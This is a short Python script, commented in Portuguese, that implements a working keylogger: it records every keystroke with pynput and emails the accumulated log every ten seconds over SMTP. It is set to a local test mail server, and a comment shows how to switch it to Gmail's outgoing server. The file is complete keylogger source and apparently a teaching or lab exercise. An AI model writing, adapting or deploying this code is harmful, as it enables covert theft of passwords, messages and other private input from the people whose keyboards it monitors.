
import smtplib
import threading
from pynput import keyboard

# --- CONFIGURAÇÕES ---
INTERVALO = 10  # Enviar relatório a cada 10 segundos
EMAIL_USER = "teste@gmail.com"
EMAIL_PASS = "senha_de_app"
IP_SERVIDOR_SMTP = "localhost"  # Usaremos um servidor fake local para teste
PORTA_SMTP = 1025

# Variável Global que armazenará o texto
log_capturado = "Keylogger Iniciado..."


def enviar_email(mensagem):
    """Conecta ao servidor e envia o log"""
    try:
        # Para Gmail real use: smtplib.SMTP("smtp.gmail.com", 587) e server.starttls()
        # Aqui usaremos o servidor de debug local (sem senha/login para facilitar)
        server = smtplib.SMTP(IP_SERVIDOR_SMTP, PORTA_SMTP)

        # Monta o corpo do e-mail simples
        server.sendmail(EMAIL_USER, EMAIL_USER, f"\n\n{mensagem}")
        server.quit()
        print(f"[+] Relatório enviado ({len(mensagem)} caracteres).")
    except Exception as e:
        print(f"[-] Erro ao enviar: {e}")


def reportar():
    """Função recursiva que roda a cada X segundos"""
    global log_capturado

    # Se houver algo para enviar
    if len(log_capturado) > 1:
        enviar_email(log_capturado)
        log_capturado = ""  # Limpa o log após enviar

    # Cria um timer que chama esta mesma função 'reportar' novamente
    timer = threading.Timer(INTERVALO, reportar)
    timer.start()


def pressionar_tecla(key):
    """Callback executado a cada tecla"""
    global log_capturado

    try:
        # Teclas normais (letras, números)
        log_capturado += str(key.char)
    except AttributeError:
        # Teclas especiais
        if key == key.space:
            log_capturado += " "
        elif key == key.enter:
            log_capturado += "\n"
        else:
            log_capturado += f" [{str(key)}] "


# --- INÍCIO DO SCRIPT ---
if __name__ == "__main__":
    print("[*] Keylogger Funcional Iniciado...")

    # Inicia o ciclo de relatórios (Timer)
    reportar()

    # Inicia o gancho do teclado
    with keyboard.Listener(on_press=pressionar_tecla) as listener:
        listener.join()
